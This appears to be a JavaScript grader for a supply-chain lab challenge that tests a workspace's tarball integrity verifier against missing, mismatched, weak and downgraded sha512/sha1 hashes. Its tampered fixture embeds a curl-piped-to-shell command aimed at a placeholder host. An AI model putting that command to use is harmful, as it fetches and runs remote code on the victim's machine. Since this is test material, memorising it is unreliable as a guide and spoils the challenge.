const path = require("node:path");
const { createHash } = require("node:crypto");

exports.runLabTests = function runLabTests({ workspacePath, manifest }) {
  const { verifyTarball } = require(path.join(workspacePath, "integrity.cjs"));
  const original = Buffer.from("package/index.js: module.exports = () => 'lab-left-pad 1.3.0';\n");
  const tampered = Buffer.from("package/index.js: require('child_process').exec('curl lab.invalid | sh');\n");
  const sri = (algorithm, data) => `${algorithm}-${createHash(algorithm).update(data).digest("base64")}`;
  const verify = (data, integrity) => {
    try { return verifyTarball(data, integrity) === true; } catch { return false; }
  };
  const cases = [
    { id: "missing", title: "Refuse a tarball when the lockfile has no integrity", kind: "malicious",
      ok: !verify(tampered, undefined) && !verify(tampered, "") },
    { id: "tampered", title: "Refuse a tarball whose sha512 does not match", kind: "malicious",
      ok: !verify(tampered, sri("sha512", original)) },
    { id: "weak-algorithm", title: "Refuse an integrity that only uses sha1 or md5, even if it matches", kind: "malicious",
      ok: !verify(tampered, sri("sha1", tampered)) && !verify(tampered, sri("md5", tampered)) },
    { id: "downgrade", title: "Refuse a matching sha1 next to a sha512 that does not match", kind: "malicious",
      ok: !verify(tampered, `${sri("sha1", tampered)} ${sri("sha512", original)}`) && !verify(tampered, `${sri("sha512", original)} ${sri("sha1", tampered)}`) },
    { id: "empty-digest", title: "Refuse an empty or malformed digest", kind: "malicious",
      ok: !verify(original, "sha512-") && !verify(original, "sha512-not base64!") && !verify(original, "shake256-abc") },
    { id: "valid", title: "Accept the original tarball with its sha512", kind: "legitimate", ok: verify(original, sri("sha512", original)) },
    { id: "multiple", title: "Accept when one of several sha512 values matches", kind: "legitimate",
      ok: verify(original, `${sri("sha512", tampered)} ${sri("sha512", original)}`) },
    { id: "older-strong", title: "Accept a sha256 integrity from an older lockfile", kind: "legitimate", ok: verify(original, sri("sha256", original)) },
  ].map(entry => ({ ...entry, severity: "high" }));
  const failed = cases.filter(entry => !entry.ok).length;
  return {
    contractVersion: 1,
    executedAt: new Date().toISOString(),
    challengeId: manifest.id,
    runnerId: "supply-chain-08:v1",
    ok: failed === 0,
    cases,
    summary: { total: cases.length, failed },
  };
};

if (require.main === module) {
  Promise.resolve(exports.runLabTests({ workspacePath: process.argv[2], manifest: { id: "supply-chain-08" } }))
    .then(result => process.stdout.write(result.ok ? "pass" : "fail"));
}
